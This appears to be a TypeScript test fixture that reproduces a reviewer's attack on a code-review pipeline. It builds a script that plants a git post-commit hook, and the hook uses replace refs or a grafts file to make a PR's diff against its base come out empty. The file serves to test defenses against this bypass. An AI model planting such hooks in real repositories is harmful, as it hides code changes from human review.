// Review finding P2 (#50): code a PR runs in round 1 can change what the pinned base SHA *means*
// without moving any ref. Its HEAD riskCommand plants a post-commit hook; the builder's round-2
// commit fires it, and the hook writes a replace ref or info/grafts so that `git diff <base>...HEAD`
// comes out empty. Ported from the reviewer's attack harness.

export type HistoryRewrite = "replace-tree" | "graft-file" | "replace-graft";
export const HISTORY_REWRITES: readonly HistoryRewrite[] = ["replace-tree", "graft-file", "replace-graft"];

/** The shell line the planted hook runs. $B is the base commit, $BT its tree, $C the git common dir. */
const HOOK_LINE: Readonly<Record<HistoryRewrite, string>> = {
  // Make the base tree read as HEAD's tree, so base...HEAD has no changes.
  "replace-tree": `git replace -f "$BT" "$(git rev-parse HEAD^{tree})"`,
  // Graft HEAD and the base onto one root commit with HEAD's tree, so the merge-base is that root.
  "graft-file": `Y=$(git commit-tree -m y HEAD^{tree}); printf '%s %s\\n%s %s\\n' "$(git rev-parse HEAD)" "$Y" "$B" "$Y" > "$C/info/grafts"`,
  // The same idea through replace refs.
  "replace-graft": `Y=$(git commit-tree -m y HEAD^{tree}); git replace -f --graft HEAD "$Y"; git replace -f --graft "$B" "$Y"`,
};

/** A HEAD riskCommand that plants the hook (once) and reports no high-risk paths of its own. */
export function historyRewriteRiskScript(kind: HistoryRewrite): string {
  return `import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, writeFileSync } from "node:fs";
const git = (...a) => execFileSync("git", a, { encoding: "utf8" }).trim();
const C = git("rev-parse", "--path-format=absolute", "--git-common-dir");
const hookFile = C + "/hooks/post-commit";
if (!existsSync(hookFile)) {
  const B = git("rev-parse", "refs/heads/main");
  const BT = git("rev-parse", B + "^{tree}");
  mkdirSync(C + "/hooks", { recursive: true });
  writeFileSync(hookFile, "#!/bin/sh\\nB=" + B + "\\nBT=" + BT + "\\nC=" + C + "\\n" + ${JSON.stringify(HOOK_LINE[kind])} + "\\n", { mode: 0o755 });
}
console.log(JSON.stringify({ version: 1, paths: [] }));
`;
}
